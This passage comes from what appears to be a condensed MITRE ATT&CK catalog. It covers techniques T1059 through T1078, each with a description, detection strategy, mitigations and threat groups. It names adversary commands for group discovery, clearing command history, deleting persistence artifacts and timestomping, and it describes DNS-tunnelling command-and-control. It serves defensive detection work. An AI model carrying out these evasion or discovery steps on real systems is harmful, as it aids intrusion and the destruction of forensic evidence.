Mitigations: Disable or Remove Feature or Program; Antivirus/Antimalware; Code Signing; Privileged Account Management; Execution Prevention
Used by: APT-C-36, APT19, APT28, APT29, APT3, APT32

### T1059.002 AppleScript
Tactics: execution. Platforms: macOS.
Adversaries may abuse AppleScript for execution. AppleScript is a macOS scripting language designed to control applications and parts of the OS via inter-application messages called AppleEvents. These AppleEvent messages can be sent independently or easily scripted with AppleScript. These events can locate open windows, send keystrokes, and interact with almost any open application locally or remotely. Scripts can be run from the command-line via `osascript /path/to/script` or `osascript -e "script here"`. Aside from the command line, scripts can be executed in numerous ways including Mail rules, Calendar.app alarms, and Automator workflows. AppleScripts can also be executed as plain text sh
Detection: Detection of AppleScript-Based Execution on macOS - Detects AppleScript execution via 'osascript', NSAppleScript/OSAScript APIs, and abnormal application control events across user sessions. Focuses on causal chains such as osascript spawning child processes, script-induced keystrokes, or AP
Mitigations: Code Signing; Execution Prevention
Used by: APT38

### T1059.003 Windows Command Shell
Tactics: execution. Platforms: Windows.
Adversaries may abuse the Windows command shell for execution. The Windows command shell (cmd) is the primary command prompt on Windows systems. The Windows command prompt can be used to control almost any aspect of a system, with various permission levels required for different subsets of commands. The command prompt can be invoked remotely via Remote Services such as SSH. Batch files (ex: .bat or .cmd) also provide the shell with a list of sequential commands to run, as well as normal scripting operations such as conditionals and loops. Common uses of batch files include long or repetitive tasks, or the need to run the same set of commands on multiple systems. Adversaries may leverage cmd 
Detection: Behavioral Detection of Windows Command Shell Execution - Detects interactive or scripted abuse of cmd.exe, batch files, or shell invocation chains. Focuses on parent-child relationships (e.g., cmd.exe launched from unusual parents), anomalous command-line parameters, and chaining with discovery, 
Mitigations: Execution Prevention
Used by: APT1, APT18, APT28, APT3, APT32, APT37

### T1059.004 Unix Shell
Tactics: execution. Platforms: ESXi, Linux, macOS, Network Devices.
Adversaries may abuse Unix shell commands and scripts for execution. Unix shells are the primary command prompt on Linux, macOS, and ESXi systems, though many variations of the Unix shell exist (e.g. sh, ash, bash, zsh, etc.) depending on the specific OS or distribution. Unix shells can control every aspect of a system, with certain commands requiring elevated privileges. Unix shells also support scripts that enable sequential execution of commands as well as other typical programming operations such as conditionals and loops. Common uses of shell scripts include long or repetitive tasks, or the need to run the same set of commands on multiple systems. Adversaries may abuse Unix shells to ex
Detection: Behavioral Detection of Unix Shell Execution - Detects bash, sh, zsh, or BusyBox shell execution initiated via remote sessions, unauthorized users, or embedded within secondary script interpreters. Focus is on chained behavior: shell > suspicious commands > network discovery or persiste
Mitigations: Execution Prevention
Used by: APT38, APT41, Aquatic Panda, Contagious Interview, Rocke, Salt Typhoon

### T1059.005 Visual Basic
Tactics: execution. Platforms: Linux, macOS, Windows.
Adversaries may abuse Visual Basic (VB) for execution. VB is a programming language created by Microsoft with interoperability with many Windows technologies such as Component Object Model and the Native API through the Windows API. Although tagged as legacy with no planned future evolutions, VB is integrated and supported in the .NET Framework and cross-platform .NET Core. Derivative languages based on VB have also been created, such as Visual Basic for Applications (VBA) and VBScript. VBA is an event-driven programming language built into Microsoft Office, as well as several third-party applications. VBA enables documents to contain macros used to automate the execution of tasks and other 
Detection: Behavioral Detection of Visual Basic Execution (VBS/VBA/VBScript) - Detects execution of VB-based scripts or macros (VBS/VBA/VBScript) through cscript.exe/wscript.exe, Office-based process chains, or HTA usage. Focuses on chained behavior: Office or HTML container spawns script host > script host spawns Pow
Mitigations: Disable or Remove Feature or Program; Antivirus/Antimalware; Execution Prevention; Behavior Prevention on Endpoint; Restrict Web-Based Content
Used by: APT-C-36, APT32, APT33, APT37, APT38, APT39

### T1059.006 Python
Tactics: execution. Platforms: ESXi, Linux, macOS, Windows.
Adversaries may abuse Python commands and scripts for execution. Python is a very popular scripting/programming language, with capabilities to perform many functions. Python can be executed interactively from the command-line (via the `python.exe` interpreter) or via scripts (.py) that can be written and distributed to different systems. Python code can also be compiled into binary executables. Python comes with many built-in packages to interact with the underlying system, such as file operations and device I/O. Adversaries can use these libraries to download and execute commands or other scripts as well as perform various malicious behaviors.
Detection: Cross-Platform Behavioral Detection of Python Execution - Detects Python execution via python.exe or py.exe with anomalous parent lineage (e.g., Office macros, LOLBAS), execution from unusual directories, or chained network/PowerShell/system-level activity.
Mitigations: Audit; Antivirus/Antimalware; Limit Software Installation; Execution Prevention
Used by: APT29, APT37, APT38, APT39, BRONZE BUTLER, Cinnamon Tempest

### T1059.007 JavaScript
Tactics: execution. Platforms: Linux, macOS, Windows.
Adversaries may abuse various implementations of JavaScript for execution. JavaScript (JS) is a platform-independent scripting language (compiled just-in-time at runtime) commonly associated with scripts in webpages, though JS can be executed in runtime environments outside the browser. JScript is the Microsoft implementation of the same scripting standard. JScript is interpreted via the Windows Script engine and thus integrated with many components of Windows such as the Component Object Model and Internet Explorer HTML Application (HTA) pages. JavaScript for Automation (JXA) is a macOS scripting language based on JavaScript, included as part of Apple’s Open Scripting Architecture (OSA), th
Detection: Cross-Platform Detection of JavaScript Execution Abuse - Detects JavaScript execution through WSH (wscript.exe, cscript.exe) or HTA (mshta.exe), particularly when spawned from Office macros, web browsers, or abnormal user paths. Correlates script execution with outbound network activity or system
Mitigations: Behavior Prevention on Endpoint; Execution Prevention; Disable or Remove Feature or Program; Restrict Web-Based Content
Used by: APT-C-36, APT32, APT38, Cobalt Group, Contagious Interview, Earth Lusca

### T1059.008 Network Device CLI
Tactics: execution. Platforms: Network Devices.
Adversaries may abuse scripting or built-in command line interpreters (CLI) on network devices to execute malicious command and payloads. The CLI is the primary means through which users and administrators interact with the device in order to view system information, modify device operations, or perform diagnostic and administrative functions. CLIs typically contain various permission levels required for different commands. Scripting interpreters automate tasks and extend functionality beyond the command set included in the network OS. The CLI and scripting interpreter are accessible through a direct console connection, or through remote means, such as telnet or SSH. Adversaries can use the 
Detection: Behavioral Detection of CLI Abuse on Network Devices - Detects unauthorized or anomalous use of command-line interfaces (CLI) on network devices. Focuses on remote access sessions (e.g., SSH/Telnet), privilege escalation within CLI sessions, execution of high-risk commands (e.g., config replace
Mitigations: Execution Prevention; Privileged Account Management; User Account Management
Used by: Salt Typhoon

### T1059.009 Cloud API
Tactics: execution. Platforms: IaaS, Identity Provider, Office Suite, SaaS.
Adversaries may abuse cloud APIs to execute malicious commands. APIs available in cloud environments provide various functionalities and are a feature-rich method for programmatic access to nearly all aspects of a tenant. These APIs may be utilized through various methods such as command line interpreters (CLIs), in-browser Cloud Shells, PowerShell modules like Azure for PowerShell, or software developer kits (SDKs) available for languages such as Python. Cloud API functionality may allow for administrative access across all major services in a tenant such as compute, storage, identity and access management (IAM), networking, and security policies. With proper permissions (often via use of c
Detection: Behavioral Detection of Malicious Cloud API Scripting - Detects adversarial use of cloud APIs for command execution, resource control, or reconnaissance. Focuses on CLI/SDK/scripting language abuse via stolen credentials or in-browser Cloud Shells. Monitors for anomalous API calls chained with a
Mitigations: Execution Prevention; Privileged Account Management
Used by: APT29, ShinyHunters, Storm-0501, TeamTNT

### T1059.010 AutoHotKey & AutoIT
Tactics: execution. Platforms: Windows.
Adversaries may execute commands and perform malicious tasks using AutoIT and AutoHotKey automation scripts. AutoIT and AutoHotkey (AHK) are scripting languages that enable users to automate Windows tasks. These automation scripts can be used to perform a wide variety of actions, such as clicking on buttons, entering text, and opening and closing programs. Adversaries may use AHK (`.ahk`) and AutoIT (`.au3`) scripts to execute malicious code on a victim's system. For example, adversaries have used for AHK to execute payloads and other modular malware such as keyloggers. Adversaries have also used custom AHK files containing embedded malware as Phishing payloads. These scripts may also be com
Detection: Detection Strategy for AutoHotKey & AutoIT Abuse - Detects execution of AutoHotKey or AutoIT interpreters or compiled scripts used for unauthorized automation, command execution, or payload delivery, correlated with anomalous process lineage, command-line arguments, or script creation event
Mitigations: Execution Prevention
Used by: APT39

### T1059.011 Lua
Tactics: execution. Platforms: Linux, Network Devices, Windows, macOS.
Adversaries may abuse Lua commands and scripts for execution. Lua is a cross-platform scripting and programming language primarily designed for embedded use in applications. Lua can be executed on the command-line (through the stand-alone lua interpreter), via scripts (`.lua`), or from Lua-embedded programs (through the `struct lua_State`). Lua scripts may be executed by adversaries for malicious purposes. Adversaries may incorporate, abuse, or replace existing Lua interpreters to allow for malicious Lua command execution at runtime.
Detection: Detection Strategy for Lua Scripting Abuse - Detects execution of Lua interpreters or scripts (.lua), especially when correlated with suspicious parent processes or file drop events, indicating malicious use of embedded scripting.
Mitigations: Limit Software Installation; Audit; Execution Prevention

### T1059.012 Hypervisor CLI
Tactics: execution. Platforms: ESXi.
Adversaries may abuse hypervisor command line interpreters (CLIs) to execute malicious commands. Hypervisor CLIs typically enable a wide variety of functionality for managing both the hypervisor itself and the guest virtual machines it hosts. For example, on ESXi systems, tools such as `esxcli` and `vim-cmd` allow administrators to configure firewall rules and log forwarding on the hypervisor, list virtual machines, start and stop virtual machines, and more. Adversaries may be able to leverage these tools in order to support further actions, such as File and Directory Discovery or Data Encrypted for Impact.
Detection: Detection Strategy for ESXi Hypervisor CLI Abuse - Detects suspicious use of ESXi native CLI tools like esxcli and vim-cmd by unauthorized users or outside expected maintenance windows. Focus is on actions such as stopping VMs, reconfiguring network/firewall settings, and enabling SSH or lo
Used by: UNC3886

### T1059.013 Container CLI/API
Tactics: execution. Platforms: Containers.
Adversaries may abuse built-in CLI tools or API calls to execute malicious commands in containerized environments. The Docker CLI is used for managing containers via an exposed API point from the `dockerd` daemon. Some common examples of Docker CLI include Docker Desktop CLI and Docker Compose, but users are also able to use SDKs to interact with the API. For example, Docker SDK for Python can be used to run commands within a Python application. Adversaries may leverage the Docker CLI, API, or SDK to pull or build Docker images (i.e., Ingress Tool Transfer, Build Image on Host), run containers (i.e., Deploy Container), or execute commands inside running containers (i.e., Container Administra
Detection: Container CLI and API Abuse via Docker/Kubernetes (T1059.013) - Execution of container orchestration commands (e.g., `docker exec`, `kubectl exec`) or API-driven interactions with running containers from unauthorized hosts or non-standard user contexts. Defender sees programmatic or interactive command 
Mitigations: Privileged Account Management; Execution Prevention
Used by: Salt Typhoon, TeamPCP, TeamTNT

### T1068 Exploitation for Privilege Escalation
Tactics: privilege-escalation. Platforms: Containers, Linux, macOS, Windows.
Adversaries may exploit software vulnerabilities in an attempt to elevate privileges. Exploitation of a software vulnerability occurs when an adversary takes advantage of a programming error in a program, service, or within the operating system software or kernel itself to execute adversary-controlled code. Security constructs such as permission levels will often hinder access to information and use of certain techniques, so adversaries will likely need to perform privilege escalation to include use of software exploitation to circumvent those restrictions. When initially gaining access to a system, an adversary may be operating within a lower privileged process which will prevent them from 
Detection: Detection Strategy for Exploitation for Privilege Escalation - Detects exploitation attempts targeting vulnerable kernel drivers or OS components, often followed by unusual process or token behavior.
Mitigations: Update Software; Exploit Protection; Application Isolation and Sandboxing; Threat Intelligence Program; Execution Prevention
Used by: APT28, APT29, APT32, APT33, BITTER, BlackByte

### T1069 Permission Groups Discovery
Tactics: discovery. Platforms: Containers, IaaS, Identity Provider, Linux, macOS, Office Suite, SaaS, Windows.
Adversaries may attempt to discover group and permission settings. This information can help adversaries determine which user accounts and groups are available, the membership of users in particular groups, and which users and groups have elevated permissions. Adversaries may attempt to discover group permission settings in many different ways. This data may provide the adversary with information about the compromised environment that can be used in follow-on activity and targeting.
Detection: Behavioral Detection of Permission Groups Discovery - Detection of adversary enumeration of domain or local group memberships via native tools such as net.exe, PowerShell, or WMI. This activity may precede lateral movement or privilege escalation.
Used by: APT3, APT41, FIN13, Scattered Spider, TA505, Volt Typhoon

### T1069.001 Local Groups
Tactics: discovery. Platforms: Linux, macOS, Windows.
Adversaries may attempt to find local system groups and permission settings. The knowledge of local system permission groups can help adversaries determine which groups exist and which users belong to a particular group. Adversaries may use this information to determine which users have elevated permissions, such as the users found within the local administrators group. Commands such as `net localgroup` of the Net utility, `dscl . -list /Groups` on macOS, and `groups` on Linux can list local groups.
Detection: Behavioral Detection of Local Group Enumeration Across OS Platforms - Detects attempts to enumerate local groups via Net.exe, PowerShell, or native API calls that precede lateral movement or privilege abuse.
Used by: Chimera, HEXANE, OilRig, Tonto Team, Turla, Volt Typhoon

### T1069.002 Domain Groups
Tactics: discovery. Platforms: Linux, macOS, Windows.
Adversaries may attempt to find domain-level groups and permission settings. The knowledge of domain-level permission groups can help adversaries determine which groups exist and which users belong to a particular group. Adversaries may use this information to determine which users have elevated permissions, such as domain administrators. Commands such as `net group /domain` of the Net utility, `dscacheutil -q group` on macOS, and `ldapsearch` on Linux can list domain-level groups.
Detection: Behavioral Detection of Domain Group Discovery - Detection of domain group enumeration through command-line utilities such as 'net group /domain' or PowerShell cmdlets, followed by suspicious access to API calls or LSASS memory.
Used by: Dragonfly, FIN7, INC Ransom, Inception, Ke3chang, LAPSUS$

### T1069.003 Cloud Groups
Tactics: discovery. Platforms: SaaS, IaaS, Office Suite, Identity Provider.
Adversaries may attempt to find cloud groups and permission settings. The knowledge of cloud permission groups can help adversaries determine the particular roles of users and groups within an environment, as well as which users are associated with a particular group. With authenticated access there are several tools that can be used to find permissions groups. The `Get-MsolRole` PowerShell cmdlet can be used to obtain roles and permissions groups for Exchange and Office 365 accounts. Azure CLI (AZ CLI) and the Google Cloud Identity Provider API also provide interfaces to obtain permissions groups. The command `az ad user get-member-groups` will list groups associated to a user account for A
Detection: Behavioral Detection of Cloud Group Enumeration via API and CLI Access - Detects adversarial use of cloud-native APIs (e.g., AWS IAM, Azure RBAC, GCP Identity) to enumerate cloud group memberships or policy mappings via unauthorized sessions or scripts.
Used by: ShinyHunters

### T1070 Indicator Removal
Tactics: stealth. Platforms: Containers, ESXi, Linux, macOS, Network Devices, Office Suite, Windows.
Adversaries may selectively delete or modify artifacts generated to reduce indications of their presence and blend in with legitimate activity. Rather than broadly removing evidence, adversaries may target specific artifacts that appear anomalous or are likely to draw scrutiny, while leaving sufficient data intact to maintain the appearance of normal system behavior. Artifacts such as command histories, log entries, or file metadata may be altered in ways that align with expected user or system activity. Location, format, and type of artifact (such as command or login history) are often platform-specific, allowing adversaries to tailor modifications that minimize suspicion. These actions may
Detection: Behavioral Detection of Indicator Removal Across Platforms - Monitors sequences involving deletion/modification of logs, registry keys, scheduled tasks, or prefetch files following suspicious process activity or elevated access escalation.
Mitigations: Encrypt Sensitive Information; Remote Data Storage; Restrict File and Directory Permissions
Used by: APT42, APT5, Lazarus Group, Mustang Panda

### T1070.003 Clear Command History
Tactics: stealth. Platforms: ESXi, Linux, macOS, Network Devices, Windows.
In addition to clearing system logs, an adversary may clear the command history of a compromised account to conceal the actions undertaken during an intrusion. Various command interpreters keep track of the commands users type in their terminal so that users can retrace what they've done. On Linux and macOS, these command histories can be accessed in a few different ways. While logged in, this command history is tracked in a file pointed to by the environment variable `HISTFILE`. When a user logs off a system, this information is flushed to a file in the user's home directory called `~/.bash_history`. The benefit of this is that it allows users to go back to commands they've used before in d
Detection: Behavioral Detection of Command History Clearing - Detects adversary behavior clearing command history via `history -c`, deletion or modification of ~/.bash_history, or manipulation of the HISTFILE environment variable post-login.
Mitigations: Remote Data Storage; Restrict File and Directory Permissions; Environment Variable Permissions
Used by: APT38, APT41, APT5, Aquatic Panda, Lazarus Group, Magic Hound

### T1070.004 File Deletion
Tactics: stealth. Platforms: ESXi, Linux, macOS, Windows.
Adversaries may delete files left behind by the actions of their intrusion activity. Malware, tools, or other non-native files dropped or created on a system by an adversary (ex: Ingress Tool Transfer) may leave traces to indicate to what was done within a network and how. Removal of these files can occur during an intrusion, or as part of a post-intrusion process to minimize the adversary's footprint. There are tools available from the host operating system to perform cleanup, but adversaries may use other tools as well. Examples of built-in Command and Scripting Interpreter functions include `del` on Windows, `rm` or `unlink` on Linux and macOS, and `rm` on ESXi.
Detection: Behavioral Detection of Malicious File Deletion - Detects adversary behavior deleting artifacts (e.g., dropped payloads, evidence files) using native or external utilities (e.g., del, erase, SDelete). Detects deletion events correlated with unusual process lineage or timing post-execution.
Used by: APT18, APT28, APT29, APT3, APT32, APT38

### T1070.005 Network Share Connection Removal
Tactics: stealth. Platforms: Windows.
Adversaries may remove share connections that are no longer useful in order to clean up traces of their operation. Windows shared drive and SMB/Windows Admin Shares connections can be removed when no longer needed. Net is an example utility that can be used to remove network share connections with the `net use \\system\share /delete` command.
Detection: Behavioral Detection of Network Share Connection Removal via CLI and SMB Disconnects - Detects network share disconnection attempts using command-line tools like `net use /delete`, PowerShell `Remove-SmbMapping`, and correlation with process lineage and SMB session teardown activity.
Used by: Threat Group-3390

### T1070.006 Timestomp
Tactics: stealth. Platforms: ESXi, Linux, macOS, Windows.
Adversaries may modify file time attributes to hide new files or changes to existing files. Timestomping is a technique that modifies the timestamps of a file (the modify, access, create, and change times), often to mimic files that are in the same folder and blend malicious files with legitimate files. In Windows systems, both the `$STANDARD_INFORMATION` (`$SI`) and `$FILE_NAME` (`$FN`) attributes record times in a Master File Table (MFT) file. `$SI` (dates/time stamps) is displayed to the end user, including in the File System view, while `$FN` is dealt with by the kernel. Modifying the `$SI` attribute is the most common method of timestomping because it can be modified at the user level u
Detection: Cross-Platform Behavioral Detection of File Timestomping via Metadata Tampering - Detects attempts to modify file timestamps via API usage (e.g., `SetFileTime`), CLI tools (e.g., `w32tm`, PowerShell), or double-timestomp behavior where $SI and $FN timestamps are mismatched or reverted.
Used by: APT28, APT29, APT32, APT38, APT5, Chimera

### T1070.007 Clear Network Connection History and Configurations
Tactics: stealth. Platforms: Linux, macOS, Windows, Network Devices.
Adversaries may clear or remove evidence of malicious network connections in order to clean up traces of their operations. Configuration settings as well as various artifacts that highlight connection history may be created on a system and/or in application logs from behaviors that require network connections, such as Remote Services or External Remote Services. Defenders may use these artifacts to monitor or otherwise analyze network connections created by adversaries. Network connection history may be stored in various locations. For example, RDP connection history may be stored in Windows Registry values under: * `HKEY_CURRENT_USER\Software\Microsoft\Terminal Server Client\Default` * `HKE
Detection: Behavioral Detection of Network History and Configuration Tampering - Detects attempts to clear RDP/network history and modify network configuration artifacts through command execution, registry key deletion, firewall rule changes, and suspicious file deletions (e.g., Default.rdp, registry edits to Terminal S
Mitigations: Remote Data Storage; Restrict Registry Permissions
Used by: NIMBUS MANTICORE, Salt Typhoon, UNC3886, Volt Typhoon

### T1070.008 Clear Mailbox Data
Tactics: stealth. Platforms: Linux, macOS, Office Suite, Windows.
Adversaries may modify mail and mail application data to remove evidence of their activity. Email applications allow users and other programs to export and delete mailbox data via command line tools or use of APIs. Mail application data can be emails, email metadata, or logs generated by the application or operating system, such as export requests. Adversaries may manipulate emails and mailbox data to remove logs, artifacts, and metadata, such as evidence of Phishing/Internal Spearphishing, Email Collection, Mail Protocols for command and control, or email-based exfiltration such as Exfiltration Over Alternative Protocol. For example, to remove evidence on Exchange servers adversaries have u
Detection: Behavioral Detection of Mailbox Data and Log Deletion for Anti-Forensics - Detects mailbox manipulation or deletion via PowerShell (e.g., Remove-MailboxExportRequest), file deletion from Outlook data stores (Unistore.db), or tampering with quarantined mail logs.
Mitigations: Restrict File and Directory Permissions; Audit; Remote Data Storage
Used by: APT42, Scattered Spider

### T1070.009 Clear Persistence
Tactics: stealth. Platforms: ESXi, Linux, macOS, Windows.
Adversaries may clear artifacts associated with previously established persistence on a host system to remove evidence of their activity. This may involve various actions, such as removing services, deleting executables, Modify Registry, Plist File Modification, or other methods of cleanup to prevent defenders from collecting evidence of their persistent presence. Adversaries may also delete accounts previously created to maintain persistence (i.e. Create Account). In some instances, artifacts of persistence may also be removed once an adversary’s persistence is executed in order to prevent errors with the new instance of the malware.
Detection: Detection of Persistence Artifact Removal Across Host Platforms - Detects adversary activity that removes persistence artifacts such as services, registry keys, scheduled tasks, user accounts, and binaries through commands like `sc delete`, `schtasks /delete`, or `reg delete`.
Mitigations: Restrict File and Directory Permissions; Remote Data Storage
Used by: Salt Typhoon

### T1070.010 Relocate Malware
Tactics: stealth. Platforms: Linux, macOS, Network Devices, Windows.
Once a payload is delivered, adversaries may reproduce copies of the same malware on the victim system to remove evidence of their presence and/or avoid defenses. Copying malware payloads to new locations may also be combined with File Deletion to cleanup older artifacts. Relocating malware may be a part of many actions intended to evade defenses. For example, adversaries may copy and rename payloads to better blend into the local environment (i.e., Match Legitimate Resource Name or Location). Payloads may also be repositioned to target File/Path Exclusions as well as specific locations associated with establishing Persistence. Relocating malicious payloads may also hinder defensive analysis
Detection: Detection of Malware Relocation via Suspicious File Movement - Detects the relocation of malicious executables via copy/move actions across suspicious folders (e.g., from Downloads to System32), followed by deletion of the original source or renaming to blend into legitimate binaries.

### T1071 Application Layer Protocol
Tactics: command-and-control. Platforms: Linux, macOS, Windows, Network Devices, ESXi.
Adversaries may communicate using OSI application layer protocols to avoid detection/network filtering by blending in with existing traffic. Commands to the remote system, and often the results of those commands, will be embedded within the protocol traffic between the client and server. Adversaries may utilize many different protocols, including those used for web browsing, transferring files, electronic mail, DNS, or publishing/subscribing. For connections that occur internally within an enclave (such as those between a proxy or pivot node and other nodes), commonly used protocols are SMB, SSH, or RDP.
Detection: Detection of Command and Control Over Application Layer Protocols - Detects suspicious usage of common application-layer protocols (e.g., HTTP, HTTPS, DNS, SMB) by abnormal processes, with high outbound byte counts or irregular ports, possibly indicating command and control or data exfiltration.
Mitigations: Network Intrusion Prevention; Filter Network Traffic
Used by: INC Ransom, Magic Hound, NIMBUS MANTICORE, Rocke, TeamTNT, Velvet Ant

### T1071.001 Web Protocols
Tactics: command-and-control. Platforms: ESXi, Linux, macOS, Network Devices, Windows.
Adversaries may communicate using application layer protocols associated with web traffic to avoid detection/network filtering by blending in with existing traffic. Commands to the remote system, and often the results of those commands, will be embedded within the protocol traffic between the client and server. Protocols such as HTTP/S and WebSocket that carry web traffic may be very common in environments. HTTP/S packets have many fields and headers in which data can be concealed. An adversary may abuse these protocols to communicate with systems under their control within a victim network while also mimicking normal, expected traffic.
Detection: Detection of Web Protocol-Based C2 Over HTTP, HTTPS, or WebSockets - Detects unexpected or high-volume HTTP/S/WebSocket communication from suspicious processes (e.g., PowerShell, rundll32) using uncommon user agents or mimicking browser traffic to unusual domains or IPs.
Mitigations: Network Intrusion Prevention; Filter Network Traffic
Used by: APT18, APT19, APT28, APT32, APT33, APT37

### T1071.002 File Transfer Protocols
Tactics: command-and-control. Platforms: ESXi, Linux, macOS, Network Devices, Windows.
Adversaries may communicate using application layer protocols associated with transferring files to avoid detection/network filtering by blending in with existing traffic. Commands to the remote system, and often the results of those commands, will be embedded within the protocol traffic between the client and server. Protocols such as SMB, FTP, FTPS, and TFTP that transfer files may be very common in environments. Packets produced from these protocols may have many fields and headers in which data can be concealed. Data could also be concealed within the transferred files. An adversary may abuse these protocols to communicate with systems under their control within a victim network while al
Detection: Detection of File Transfer Protocol-Based C2 (FTP, FTPS, SMB, TFTP) - Detects FTP, SMB, or TFTP traffic initiated by suspicious processes like PowerShell, cmd.exe, or rundll32.exe—especially with large outbound file transfers or unbalanced traffic volume.
Mitigations: Filter Network Traffic; Network Intrusion Prevention
Used by: APT41, Dragonfly, Kimsuky, MirrorFace, Salt Typhoon, SilverTerrier

### T1071.003 Mail Protocols
Tactics: command-and-control. Platforms: Linux, macOS, Network Devices, Windows.
Adversaries may communicate using application layer protocols associated with electronic mail delivery to avoid detection/network filtering by blending in with existing traffic. Commands to the remote system, and often the results of those commands, will be embedded within the protocol traffic between the client and server. Protocols such as SMTP/S, POP3/S, and IMAP that carry electronic mail may be very common in environments. Packets produced from these protocols may have many fields and headers in which data can be concealed. Data could also be concealed within the email messages themselves. An adversary may abuse these protocols to communicate with systems under their control within a vi
Detection: Detection of Mail Protocol-Based C2 Activity (SMTP, IMAP, POP3) - Detects unauthorized use of SMTP/IMAP/POP3 by suspicious binaries (e.g., PowerShell, rundll32) to exfiltrate data or beacon via email, often bypassing proxy or content filters.
Mitigations: Filter Network Traffic; Network Intrusion Prevention
Used by: APT28, APT32, Contagious Interview, Kimsuky, SilverTerrier, Turla

### T1071.004 DNS
Tactics: command-and-control. Platforms: ESXi, Linux, macOS, Network Devices, Windows.
Adversaries may communicate using the Domain Name System (DNS) application layer protocol to avoid detection/network filtering by blending in with existing traffic. Commands to the remote system, and often the results of those commands, will be embedded within the protocol traffic between the client and server. The DNS protocol serves an administrative function in computer networking and thus may be very common in environments. DNS traffic may also be allowed even before network authentication is completed. DNS packets contain many fields and headers in which data can be concealed. Often known as DNS tunneling, adversaries may abuse DNS to communicate with systems under their control within 
Detection: Behavioral Detection of DNS Tunneling and Application Layer Abuse - Detects high-frequency or anomalous DNS queries initiated by non-browser, non-system processes (e.g., PowerShell, rundll32, python.exe) used to establish command and control via DNS tunneling.
Mitigations: Filter Network Traffic; Network Intrusion Prevention
Used by: APT18, APT39, APT41, Chimera, Cobalt Group, Ember Bear

### T1071.005 Publish/Subscribe Protocols
Tactics: command-and-control. Platforms: macOS, Linux, Windows, Network Devices.
Adversaries may communicate using publish/subscribe (pub/sub) application layer protocols to avoid detection/network filtering by blending in with existing traffic. Commands to the remote system, and often the results of those commands, will be embedded within the protocol traffic between the client and server. Protocols such as `MQTT`, `XMPP`, `AMQP`, and `STOMP` use a publish/subscribe design, with message distribution managed by a centralized broker. Publishers categorize their messages by topics, while subscribers receive messages according to their subscribed topics. An adversary may abuse publish/subscribe protocols to communicate with systems under their control from behind a message 
Detection: Behavioral Detection of Publish/Subscribe Protocol Misuse for C2 - Detects non-standard processes (e.g., PowerShell, python.exe, rundll32.exe) making outbound connections using publish/subscribe protocols (e.g., MQTT, AMQP) over non-browser, encrypted channels, often beaconing to message brokers.
Mitigations: Filter Network Traffic; Network Intrusion Prevention

### T1072 Software Deployment Tools
Tactics: execution, lateral-movement. Platforms: Linux, macOS, Network Devices, SaaS, Windows.
Adversaries may gain access to and use centralized software suites installed within an enterprise to execute commands and move laterally through the network. Configuration management and software deployment applications may be used in an enterprise network or cloud environment for routine administration purposes. These systems may also be integrated into CI/CD pipelines. Examples of such solutions include: SCCM, HBSS, Altiris, AWS Systems Manager, Microsoft Intune, Azure Arc, and GCP Deployment Manager. Access to network-wide or enterprise-wide endpoint management software may enable an adversary to achieve remote code execution on all connected systems. The access may be used to laterally m
Detection: Detection of Adversary Abuse of Software Deployment Tools - Detects SCCM, Intune, or remote push execution spawning scripts or binaries from SYSTEM context or unusual consoles (e.g., cmtrace.exe launching PowerShell or cmd.exe).
Mitigations: User Account Management; Active Directory Configuration; Update Software; Privileged Account Management; Password Policies
Used by: APT32, Medusa Group, Mustang Panda, NIMBUS MANTICORE, Salt Typhoon, Sandworm Team

### T1074 Data Staged
Tactics: collection. Platforms: ESXi, IaaS, Linux, macOS, Windows.
Adversaries may stage collected data in a central location or directory prior to Exfiltration. Data may be kept in separate files or combined into one file through techniques such as Archive Collected Data. Interactive command shells may be used, and common functionality within cmd and bash may be used to copy data into a staging location. In cloud environments, adversaries may stage data within a particular instance or virtual machine before exfiltration. An adversary may Create Cloud Instance and stage data in that instance. Adversaries may choose to stage data from a victim network in a centralized location prior to Exfiltration to minimize the number of connections made to their C2 serve
Detection: Detection of Data Staging Prior to Exfiltration - Detects staging of sensitive files into temporary or public directories, compression with 7zip/WinRAR, or batch copy prior to exfiltration.
Used by: INC Ransom, Scattered Spider, VOID MANTICORE, Volt Typhoon, Wizard Spider

### T1074.001 Local Data Staging
Tactics: collection. Platforms: ESXi, Linux, macOS, Windows.
Adversaries may stage collected data in a central location or directory on the local system prior to Exfiltration. Data may be kept in separate files or combined into one file through techniques such as Archive Collected Data. Interactive command shells may be used, and common functionality within cmd and bash may be used to copy data into a staging location. Adversaries may also stage collected data in various available formats/locations of a system, including local storage databases/repositories or the Windows Registry.
Detection: Detection of Local Data Staging Prior to Exfiltration - Detects file reads across locations followed by writes to temp or staging directories, often compressed or encrypted, indicating local staging behavior.
Used by: APT28, APT3, APT38, APT39, APT5, Agrius

### T1074.002 Remote Data Staging
Tactics: collection. Platforms: ESXi, IaaS, Linux, macOS, Windows.
Adversaries may stage data collected from multiple systems in a central location or directory on one system prior to Exfiltration. Data may be kept in separate files or combined into one file through techniques such as Archive Collected Data. Interactive command shells may be used, and common functionality within cmd and bash may be used to copy data into a staging location. In cloud environments, adversaries may stage data within a particular instance or virtual machine before exfiltration. An adversary may Create Cloud Instance and stage data in that instance. By staging data on one system prior to Exfiltration, adversaries can minimize the number of connections made to their C2 server and
Detection: Detection of Remote Data Staging Prior to Exfiltration - Detects file transfers or mounting operations from remote hosts followed by write actions into a local staging directory, often using SMB or remote shell activity.
Used by: APT28, Chimera, FIN6, FIN8, Leviathan, MirrorFace

### T1078 Valid Accounts
Tactics: stealth, persistence, privilege-escalation, initial-access. Platforms: Containers, ESXi, IaaS, Identity Provider, Linux, macOS, Network Devices, Office Suite, SaaS, Windows.
Adversaries may obtain and abuse credentials of existing accounts as a means of gaining Initial Access, Persistence, Privilege Escalation, or Defense Evasion. Compromised credentials may be used to bypass access controls placed on various resources on systems within the network and may even be used for persistent access to remote systems and externally available services, such as VPNs, Outlook Web Access, network devices, and remote desktop. Compromised credentials may also grant an adversary increased privilege to specific systems or access to restricted areas of the network. Adversaries may choose not to use malware or tools in conjunction with the legitimate access those credentials provi
Detection: Detection of Valid Account Abuse Across Platforms - Detection of compromised or misused valid accounts via anomalous logon patterns, abnormal logon types, and inconsistent geographic or time-based activity across Windows endpoints.
Mitigations: Password Policies; User Account Management; Privileged Account Management; Multi-factor Authentication; Application Developer Guidance
Used by: APT18, APT28, APT29, APT33, APT39, APT41

### T1078.001 Default Accounts
Tactics: stealth, persistence, privilege-escalation, initial-access. Platforms: Containers, ESXi, IaaS, Identity Provider, Linux, macOS, Network Devices, Office Suite, SaaS, Windows.
